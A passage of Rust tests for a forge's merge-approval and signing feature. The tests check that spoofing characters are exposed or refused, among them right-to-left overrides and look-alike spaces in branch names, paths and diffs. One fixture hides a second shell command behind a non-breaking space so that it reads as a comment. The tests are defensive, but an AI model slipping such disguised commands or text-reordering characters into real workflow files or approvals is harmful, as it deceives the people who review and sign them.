        assert_eq!(r["branch"], "agent/x<U+202E>y");
        assert!(matches!(merge_signable(&f.forge.root, &action), Signable::No(why) if why.contains("Rename it")));
    }

    #[test]
    fn a_space_that_is_not_one_is_written_out_in_a_diff_and_refused_in_a_name() {
        let (f, head) = protected();
        let paths = [WF.to_string()];
        let main = crate::git::resolve(&f.bare, crate::base::MAIN).unwrap();
        let digest = crate::policy::protected_digest(&f.bare, main.as_deref(), &head, &paths).unwrap();
        for ch in ['\u{A0}', '\u{2003}', '\u{3000}', '\u{2800}'] {
            let code = format!("<U+{:04X}>", ch as u32);
            // In the branch's name, in a path, and so in the text that is signed.
            let branch = crate::policy::merge_action("r", &format!("refs/heads/agent/x{ch}y"), &head, &paths, &digest);
            let path = crate::policy::merge_action("r", "refs/heads/agent/x", &head, &[format!("{WF}{ch}")], &digest);
            for action in [branch, path, format!("deploy{ch}it")] {
                assert!(unsafe_text_reason(&action).is_some_and(|w| w.contains("spaces")), "{action:?}");
                assert!(spelled(&action).contains(&code) && !spelled(&action).contains(ch), "{action:?}");
                if crate::policy::parse_merge_action(&action).is_some() {
                    assert!(matches!(merge_signable(&f.forge.root, &action), Signable::No(why) if why.contains("Rename it")), "{action:?}");
                }
            }
            let shown = protected_diff(&f.bare, crate::git::EMPTY_TREE, &head, &[format!("{WF}{ch}")], &[]);
            assert!(matches!(shown, ProtectedDiff::Unshowable(why) if why.contains("path")));
        }
        let head = f.commit_file("agent/x", None, WF, "name: build\nrun: true\u{A0}# harmless ; echo more\n");
        let r = merge_review(&f.forge.root, &action_for(&f, &head));
        assert!(r["diff"].as_str().unwrap().contains("+run: true<U+00A0># harmless ; echo more"), "{r}");
        assert_eq!((r["diff_ok"].as_bool(), r["diff_marks"].as_array().unwrap().len()), (Some(true), 1), "{r}");
    }

    #[test]
    fn what_is_signed_is_drawn_in_the_order_of_its_characters() {
        // Right-to-left letters reorder a line with no formatting character in it: every place
        // that shows the diff, the paths or the signed text overrides the direction.
        let css = include_str!("../assets/mf.css");
        let rule = css.split("unicode-bidi: bidi-override").next().unwrap().rsplit('}').next().unwrap();
        for place in ["#diff", "#action", "#review h2", "#review .ma-exact", "#review > .ma-callout", ".mf-bytes"] {
            assert!(rule.contains(place), "{place} in {rule}");
        }
        assert!(css.contains("direction: ltr; unicode-bidi: bidi-override"));
        assert!(crate::web::needs_page().contains("el('span', a.shown || a.action, 'mf-bytes')"));
    }

    #[test]
    fn a_path_that_reorders_text_has_no_diff_shown() {
        let (f, head) = protected();
        let shown = protected_diff(&f.bare, crate::git::EMPTY_TREE, &head, &[format!("{WF}\u{202E}")], &[]);
        assert!(matches!(shown, ProtectedDiff::Unshowable(why) if why.contains("path")));
    }

    #[test]
    fn a_read_that_fails_is_told_apart_from_a_change_that_cant_be_shown() {
        let (f, head) = protected();
        let action = action_for(&f, &head);
        crate::git::fail_diff_with_for_test(Some("simulated diff failure"));
        assert!(matches!(merge_signable(&f.forge.root, &action), Signable::Unread(_)));
        assert_eq!(merge_signable(&f.forge.root, &action), Signable::Yes);
    }

    #[test]
    fn a_replace_ref_or_an_ignore_setting_changes_nothing_shown() {
        let (f, head) = protected();
        let action = action_for(&f, &head);
        let real = f.git(&["rev-parse", &format!("{head}:{WF}")]);
        std::fs::write(f.d.path().join("w/other"), "name: build\nrun: true\n").unwrap();
        let other = f.git(&["--git-dir", f.bare.to_str().unwrap(), "hash-object", "-w", f.d.path().join("w/other").to_str().unwrap()]);
        f.git(&["--git-dir", f.bare.to_str().unwrap(), "update-ref", &format!("refs/replace/{real}"), &other]);
        let r = merge_review(&f.forge.root, &action);
        assert!(r["diff"].as_str().unwrap().contains("+run: echo signed"), "{r}");
        assert_eq!(action_for(&f, &head), action);

        let gitlink = f.commit_entry("agent/x", None, "160000", ".mf/workflows/sub", &head);
        f.git(&["--git-dir", f.bare.to_str().unwrap(), "config", "diff.ignoreSubmodules", "all"]);
        let r = merge_review(&f.forge.root, &action_for(&f, &gitlink));
        assert!(r["diff"].as_str().unwrap().contains(&format!("+Subproject commit {head}")), "{r}");
    }

    #[test]
    fn mode_only_and_symlink_only_protected_changes_are_shown_in_full() {
        let (f, _) = protected();
        let oid = f.git(&["rev-parse", &format!("refs/heads/agent/x:{WF}")]);
        let head = f.commit_entry("agent/x", None, "100755", WF, &oid);
        let action = action_for(&f, &head);
        let r = merge_review(&f.forge.root, &action);
        assert_eq!(r["diff_ok"].as_bool(), Some(true), "{r}");
        let diff = r["diff"].as_str().unwrap();
        assert!(diff.contains("old mode 100644") && diff.contains("new mode 100755"), "{diff}");

        let (f, _) = protected();
        let w = f.d.path().join("w");
        std::fs::remove_file(w.join(WF)).unwrap();
        std::os::unix::fs::symlink("protected-target", w.join(WF)).unwrap();
        f.git(&["add", "-A"]);
        f.git(&["commit", "-q", "-m", "link"]);
        let head = f.publish("agent/x");
        let action = action_for(&f, &head);
        let r = merge_review(&f.forge.root, &action);
        assert_eq!(r["diff_ok"].as_bool(), Some(true), "{r}");
        let diff = r["diff"].as_str().unwrap();
        assert!(diff.contains("protected-target") && diff.contains("120000"), "{diff}");
    }

    #[test]
    fn the_approval_page_uses_the_pages_stylesheet_and_puts_its_answer_at_the_button() {
        let page = approve_page();
        assert!(!page.contains("<style") && !page.contains("style="), "no inline style: the server's CSP allows only same-origin stylesheets");
        assert!(!page.contains("#1a7f37") && !page.contains("#c33"), "no hard-coded colours in the page");
        let css = include_str!("../assets/mf.css");
        let rules = css.split("/* The approval page (mf-up6x)").nth(1).and_then(|s| s.split("/* What the machine says").next()).expect("the approval page's stylesheet block");
        assert!(!rules.contains("overflow-x: hidden"), "the page is not masked by hiding overflow");
        assert!(!rules.contains("#review #diff") && !rules.contains("max-height"), "the protected diff is not cut to a scrolling box");
        for rule in [
            "body.mf-approve #diff .add { color: var(--ma-b-text); }",
            "body.mf-approve #diff .del { color: var(--ma-a-text); }",
            "body.mf-approve #out { display: block;",
            "body.mf-approve #out:not(:empty)",
            "body.mf-approve a:focus-visible { outline: 2px solid var(--ma-focus); outline-offset: 3px; }",
            "body.mf-approve #onward { margin-block: var(--ma-h) 0; }",
        ] {
            assert!(rules.contains(rule), "{rule}");
        }
        let (review, action, out, go) = (page.find("id=\"review\"").unwrap(), page.find("id=\"action\"").unwrap(), page.find("id=\"out\"").unwrap(), page.find("id=\"go\"").unwrap());
        let onward = page.find("id=\"onward\"").unwrap();
        assert!(review < action && action < out && out < go && go < onward, "the diff comes first, the answer sits just above the button, and the way on is last");
        assert!(page.contains(r#"<p id="onward"><a href="/ui/needs">What needs you</a></p>"#), "a plain link onward");
        assert!(page.contains(r#"id="out" role="status" aria-live="polite" aria-atomic="true""#), "the answer is a live region");
        assert!(page.find("classList.add('mf-approve')").unwrap() < page.find("<h1>Approve").unwrap(), "the page's class is set before its content draws");
        let js = &page[page.find("function showReview").unwrap()..];
        assert!(js.find("r.diff").unwrap() < js.find("r.title").unwrap(), "the diff is drawn before the title, author and reviewer");
        assert!(js.contains("el('dl', 'ma-facts')"), "the facts use ma's part");
        assert!(js.contains("callout(r.problem, 'problem')"), "a problem uses ma's callout");
        assert!(js.find("r.problem").unwrap() < js.find("r.paths").unwrap(), "a problem callout is drawn above the protected diff");
        assert!(!js.contains("The diff is cut here"), "no muted line is put after the diff");
        assert!(js.contains("if (r.diff)"), "no diff box is drawn when there is no diff to show");
        assert!(!js.contains("d.tabIndex"), "the diff does not scroll inside itself, so it is not a focus stop");
        assert!(js.contains("say('Waiting for your passkey…')"), "the person sees that the passkey prompt is awaited");
        assert!(js.contains("say('Waiting for your passkey…'); revealAnswer();"), "the waiting answer keeps the button in view");
        assert!(js.contains("addEventListener('keydown', e => { if (e.repeat) e.preventDefault(); })"), "a held Enter does not sign again when focus returns");
        assert!(js.contains("c.tabIndex = -1; c.focus({preventScroll: true})"), "an ended request focuses its callout");
        assert!(js.contains("document.getElementById('review').replaceChildren(); say('Approved.')"), "the lost finish answer leaves one message");
        assert!(js.contains("const said = data && data.error"), "a load failure keeps the server's own words");
        assert!(js.contains("go.hidden = true; go.disabled = true;"), "a failed load hides the action and disables the button");
        assert!(js.contains("No approval has this id. Check the link, or ask for a new approval."), "an unknown id says what to do");
        assert!(js.contains("mf could not be reached, so this approval did not load. Check the connection and reload the page."), "an unreachable mf says what happened");
        assert!(js.contains("go.focus({preventScroll: true})"), "focus returns to the button after a refusal");
        assert!(js.contains("e.name === 'NotAllowedError' || e.name === 'AbortError'"), "only a cancelled or timed-out passkey gets the plain refusal");
        assert!(js.contains("Not approved: cancelled, or it took too long. Nothing was signed."), "the exact refusal sentence");
        assert!(js.contains("replace(/\\s*See:\\s*https?:\\/\\/\\S+/gi, '')") && js.contains("replace(/https?:\\/\\/\\S+/gi, '')"), "no web address of the browser's ever appears");
        assert!(js.contains("else if (o.message) {"), "a refused or replaced request is said once, in its callout");
        assert!(js.contains("revealAnswer();") && js.contains("scrollIntoView({block: 'nearest'})"), "the answer and button are brought into view without jumping");
    }
}
